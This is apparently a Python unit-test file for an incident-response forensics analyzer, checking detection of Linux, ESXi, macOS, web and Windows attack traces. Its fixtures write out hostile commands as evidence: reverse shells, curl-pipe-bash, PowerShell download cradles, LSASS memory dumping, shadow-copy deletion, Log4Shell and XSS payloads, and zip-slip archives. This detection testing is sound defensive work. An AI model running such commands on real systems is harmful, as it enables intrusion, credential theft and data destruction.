import io, json, os, subprocess, sys, tarfile, tempfile, unittest, zipfile
sys.path.insert(0, os.path.dirname(os.path.dirname(os.path.abspath(__file__))))
from ufir import analyze as A, report as R
ROOT = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))

def case(files, osname="linux", tz="+0000", **kw):
    d = tempfile.mkdtemp(); ev = os.path.join(d, "ev")
    files = {"meta.json": json.dumps(dict(os=osname, host="h1", tz_offset=tz, collected_utc="2026-01-05T00:00:00Z")), **files}
    for n, t in files.items():
        p = os.path.join(ev, n); os.makedirs(os.path.dirname(p), exist_ok=True)
        with open(p, "wb") as f: f.write(t if isinstance(t, bytes) else t.encode())
    out = os.path.join(d, "out"); r = A.analyse(ev, out, log=lambda *a: None, **kw); R.write(r, out, log=lambda *a: None)
    return r, out
rules = lambda r, sev=2: {g["rule"] for g in r["groups"] if g["sev"] >= sev}

class T(unittest.TestCase):
    def test_linux_bruteforce_chain(self):
        l = [f"Jan  4 10:{i//60:02}:{i%60:02} h1 sshd[1]: Failed password for root from 45.9.148.3 port 5 ssh2" for i in range(60)]
        l += ["Jan  4 10:02:00 h1 sshd[1]: Accepted password for root from 45.9.148.3 port 5 ssh2",
              "Jan  4 10:03:00 h1 sudo[9]:     bob : TTY=pts/0 ; PWD=/ ; USER=root ; COMMAND=/bin/bash -c bash -i >& /dev/tcp/45.9.148.3/4444 0>&1"]
        r, out = case({"files/var/log/auth.log": "\n".join(l), "files/root/.bash_history": "#1767521000\ncurl http://45.9.148.3/x.sh | bash\nunset HISTFILE\nls\n",
            "files/etc/passwd": "root:x:0:0::/root:/bin/sh\nsys2:x:0:0::/:/bin/sh\n", "files/etc/cron.d/x": "* * * * * root /dev/shm/.k\n", "process/proc_exe.txt": "77\t/tmp/.x (deleted)\t/\n"})
        self.assertLessEqual({"bruteforce", "bruteforce-ok", "reverse-shell", "pipe-shell", "history-off", "uid0", "persist-tmp", "proc-tmp"}, rules(r))
        self.assertEqual(r["entry"]["finding"]["rule"], "bruteforce-ok"); self.assertEqual(r["entry"]["confidence"], "Strong")
        self.assertEqual(r["verdict"], "Compromise indicated"); x = next(i for i in r["iocs"] if i["value"] == "45.9.148.3"); self.assertIn("Reverse shell", x["did"]); self.assertEqual(x["sev"], 4); self.assertIsNotNone(x["first"])
    def test_esxi(self):
        r, _ = case({"files/var/run/log/shell.log": "2026-01-04T01:00:00.000Z shell[100]: [root]: esxcli system settings advanced set -o /User/execInstalledOnly -i 0\n2026-01-04T01:01:00.000Z In(14) shell[100]: [root]: esxcli vm process kill --type=force --world-id=5\n2026-01-04T01:01:10.000Z shell[100]: [root]: vim-cmd vmsvc/snapshot.removeall 3\n",
            "files/datastore_files.tsv": "".join(f"1767488500\t9\troot\t644\t/vmfs/volumes/ds/vm{i}/a.{e}.locked9\n" for i in range(10) for e in ("vmdk", "vmx", "vmsd")), "system/acceptance.txt": "CommunitySupported\n"}, "esxi")
        self.assertLessEqual({"esxi-kill-vm", "esxi-snap-del", "esxi-exec-policy", "ransom-ext", "esxi-accept"}, rules(r))
        self.assertEqual(r["verdict"], "Compromise indicated")
    def test_macos(self):
        r, _ = case({"files/Library/LaunchDaemons/x.plist": "<plist><array>\n<string>/private/tmp/agent</string></array></plist>\n", "files/Users/a/.zsh_history": ": 1767488400:0;xattr -d com.apple.quarantine /tmp/a.app\n: 1767488401:0;osascript -e 'display dialog \"Enter password\" with hidden answer'\n"}, "macos")
        self.assertLessEqual({"persist-tmp", "mac-gatekeeper", "mac-prompt"}, rules(r))
    def test_web(self):
        a = '9.9.9.9 - - [04/Jan/2026:10:00:00 +0530] "GET %s HTTP/1.1" %d 5 "-" "x"\n'
        r, _ = case({"files/var/log/nginx/access.log": a % ("/?x=$%7bjndi:ldap://e/a%7d", 200) + a % ("/a.php?cmd=id", 200) + a % ("/../../../../etc/passwd", 404) + a % ("/index.html", 200)})
        self.assertLessEqual({"web-log4shell", "web-shell"}, rules(r, 3)); self.assertNotIn("web-traversal", rules(r)); self.assertEqual(r["groups"][0]["first"].hour, 4)
    def test_clean_host_is_quiet(self):
        r, _ = case({"files/var/log/auth.log": "Jan  4 10:00:00 h1 sshd[1]: Failed password for bob from 10.0.0.5 port 1 ssh2\nJan  4 10:00:09 h1 sshd[1]: Accepted password for bob from 10.0.0.5 port 1 ssh2\nJan  4 10:01:00 h1 sudo[2]: bob : TTY=pts/0 ; PWD=/ ; USER=root ; COMMAND=/usr/bin/apt upgrade\n",
            "files/home/bob/.bash_history": "ls\ncd /tmp\ncat /var/log/syslog\ntar xzf a.tar.gz\nrm -rf build\ngit pull\n", "files/changed_files.tsv": "".join(f"1767488500\t9\tb\t644\t/home/bob/a{i}.json.gz\n" for i in range(50))})
        self.assertEqual(rules(r), set()); self.assertTrue(r["verdict"].startswith("No clear sign"))
    def test_log_year_and_timezone(self):
        r, _ = case({"files/var/log/auth.log": "Dec 31 23:00:00 h1 sshd[1]: Accepted password for a from 8.8.8.8 port 1 ssh2\n"}, tz="+0530")
        self.assertEqual(r["groups"][0]["first"].isoformat(), "2025-12-31T17:30:00+00:00")
    def test_hostile_evidence_is_escaped(self):
        r, out = case({"files/root/.bash_history": "curl http://e/<script>alert(1)</script>\x01 | sh\n=cmd|' /c calc'!A1 nc -e /bin/sh 1.1.1.1 4\n"})
        self.assertNotIn("<script>alert", open(out + "/report.html").read()); self.assertTrue(os.path.getsize(out + "/report.docx") > 9000)
        self.assertEqual(A.cell("=1+1"), "'=1+1")
    def test_archives_cannot_escape(self):
        d = tempfile.mkdtemp(); z = d + "/a.zip"
        with zipfile.ZipFile(z, "w") as f: f.writestr("../../evil.txt", "x"); f.writestr("h\\files\\ok.txt", "y")
        p = A.unpack(z, d + "/o/x"); self.assertFalse(os.path.exists(d + "/evil.txt")); self.assertTrue(os.path.exists(os.path.join(p, "files/ok.txt")))
        with tarfile.open(d + "/a.tar.gz", "w:gz") as t: i = tarfile.TarInfo("../evil2"); i.size = 1; t.addfile(i, io.BytesIO(b"x"))
        with self.assertRaises(tarfile.TarError): A.unpack(d + "/a.tar.gz", d + "/o2")
    def test_tampering_detected(self):
        import hashlib
        r, _ = case({"a.txt": "changed", "MANIFEST.sha256": hashlib.sha256(b"orig").hexdigest() + "  ./a.txt\n" + "0" * 64 + "  ./gone.txt\n"})
        self.assertEqual((r["manifest"][1], r["manifest"][2]), (["./a.txt"], ["./gone.txt"]))
    def test_iocs(self):
        d = tempfile.mkdtemp() + "/i.txt"; open(d, "w").write("evil.example # c2\n")
        r, _ = case({"files/var/log/syslog": "Jan  4 10:00:00 h1 x: lookup evil.example\n"}, iocs=d); self.assertIn("ioc-text", rules(r))
    def test_ssh_collection(self):
        """Fake ssh that runs the remote command locally: checks upload, download, hash check and clean-up."""
        d = tempfile.mkdtemp(); b = d + "/bin"; os.makedirs(b); os.makedirs(d + "/remote")
        open(b + "/ssh", "w").write('#!/bin/sh\nfor c; do :; done\nexec sh -c "$c"\n'); os.chmod(b + "/ssh", 0o755)
        p = subprocess.run([sys.executable, ROOT + "/ufir.py", "collect", "--ssh", "u@h", "--remote-dir", d + "/remote", "-o", d + "/ev", "-d", "0"], env={**os.environ, "PATH": b + ":" + os.environ["PATH"]}, capture_output=True, text=True)
        self.assertEqual(p.returncode, 0, p.stderr + p.stdout); self.assertEqual(os.listdir(d + "/remote"), []); self.assertEqual(len(os.listdir(d + "/ev")), 1)
    def test_missing_evidence_is_not_called_clean(self):
        self.assertTrue(case({})[0]["verdict"].startswith("No result"))
        self.assertTrue(case({"files/home/b/.bash_history": "ls\n"})[0]["verdict"].startswith("Inconclusive"))
    def test_windows_case_types(self):
        """One simulated event per common incident type, sent through the event-log rules."""
        from datetime import datetime, timezone
        from collections import defaultdict
        from ufir import parsers as P
        ts = datetime(2026, 1, 4, tzinfo=timezone.utc)
        def ev(chan, eid, **d):
            c = P.Case("/", {"os": "windows"}, timezone.utc, print); t = defaultdict(dict)
            P._event(c, chan, eid, ts, lambda k: d.get(k, ""), d, "x", t); return {(f["rule"], f["sev"]) for f in c.findings}
        S, Y, PS = "Security", "System", "Microsoft-Windows-PowerShell/Operational"
        repl = "{1131f6aa-9c07-11d1-f79f-00c04fc2dcd2}"
        for want, sev, got in [
            ("log-cleared", 3, ev(S, 1102)), ("priv-group", 3, ev(S, 4728, TargetSid="S-1-5-21-1-512", MemberName="x")),
            ("dcsync", 4, ev(S, 4662, Properties=repl, SubjectUserName="bob")), ("kerberoast", 2, ev(S, 4769, TicketEncryptionType="0x17", ServiceName="sql", Status="0x0")),
            ("rdp-logon", 2, ev(S, 4624, LogonType="10", TargetUserName="bob", IpAddress="45.9.148.3")),
            ("ps-encoded", 2, ev(S, 4688, CommandLine="powershell.exe -nop -w hidden -enc " + "QUJD" * 20)),
            ("shadow-delete", 4, ev(S, 4688, CommandLine="vssadmin.exe delete shadows /all /quiet")), ("cred-dump", 4, ev(S, 4688, CommandLine="rundll32 C:\\Windows\\System32\\comsvcs.dll, MiniDump 612 a.dmp full")),
            ("lolbin-proxy", 3, ev(S, 4688, CommandLine="mshta.exe https://e.example/a.hta")), ("ps-download", 3, ev(PS, 4104, ScriptBlockText="IEX (New-Object Net.WebClient).DownloadString('http://e/a')")),
            ("lateral-tool", 3, ev(Y, 7045, ServiceName="PSEXESVC", ImagePath="%SystemRoot%\\PSEXESVC.exe")), ("exfil-tool", 2, ev(S, 4688, CommandLine="rclone.exe copy D:\\data remote:x")),
            ("defender-disabled", 3, ev("Microsoft-Windows-Windows Defender/Operational", 5001)), ("wmi-sub", 3, ev("Microsoft-Windows-WMI-Activity/Operational", 5861, CONSUMER="evil")),
        ]: self.assertIn((want, sev), got, want)
        for quiet in (ev(S, 4662, Properties=repl, SubjectUserName="DC1$"), ev(S, 4688, CommandLine="C:\\Windows\\System32\\svchost.exe -k netsvcs"), ev(S, 4624, LogonType="3", TargetUserName="PC$", IpAddress="10.0.0.2")): self.assertEqual({r for r, v in quiet if v >= 2}, set())
    def menu(self, *keys):
        p = subprocess.run([sys.executable, "-B", ROOT + "/ufir.py"], input="\n".join(keys) + "\n", capture_output=True, text=True, timeout=60); return p.stdout + p.stderr
    @unittest.skipUnless(sys.platform == "linux", "menu order depends on this system")
    def test_menu_os_then_place_then_path(self):
        d = tempfile.mkdtemp()
        o = self.menu("9x", "1", "1", "2", "/no/such/folder", d)            # Windows: "this system" is refused on Linux
        self.assertIn("not Windows", o); self.assertIn("does not exist", o)
        self.assertEqual(sorted(set(os.listdir(d + "/forensics_kit_windows")) - {"collect_with_RAM.bat"}), ["START_HERE.txt", "collect.bat", "collect.ps1", "tools"])
        self.menu("1", "2", d); self.assertTrue(os.path.isdir(d + "/forensics_kit_windows_2"))   # never overwrites
        self.menu("2", "2", "1", d); self.assertIn("collect.sh", os.listdir(d + "/forensics_kit_linux")); self.assertNotIn("collect.ps1", os.listdir(d + "/forensics_kit_linux"))
    def test_ftk_folder_goes_into_windows_kit(self):
        import shutil
        d = tempfile.mkdtemp(); shutil.copytree(ROOT + "/collectors", d + "/collectors"); shutil.copy(ROOT + "/ufir.py", d); shutil.copytree(ROOT + "/ufir", d + "/ufir")
        os.makedirs(d + "/collectors/tools/FTK_Imager", exist_ok=True); open(d + "/collectors/tools/FTK_Imager/FTK Imager.exe", "w").close()
        for o, want in (("windows", True), ("linux", False)):
            subprocess.run([sys.executable, "-B", d + "/ufir.py", "kit", d + "/" + o, "--os", o], check=True, capture_output=True)
            self.assertEqual(os.path.exists(d + f"/{o}/tools/FTK_Imager/FTK Imager.exe"), want)

class Ram(unittest.TestCase):
    def test_cut_images_are_recognised(self):
        from ufir.analyze import cut_dump
        with tempfile.TemporaryDirectory() as d:
            p = os.path.join(d, "memory.raw")
            for size, bad in ((4286578688, True), (8 << 30, False), (2 << 30, False)):
                with open(p, "wb") as f: f.truncate(size)          # sparse, takes no space
                self.assertEqual(bool(cut_dump(p)), bad, size)
            with open(os.path.join(d, "winpmem_output.txt"), "w") as f: f.write("Failed to write padding")
            self.assertTrue(cut_dump(p))

if __name__ == "__main__": unittest.main()
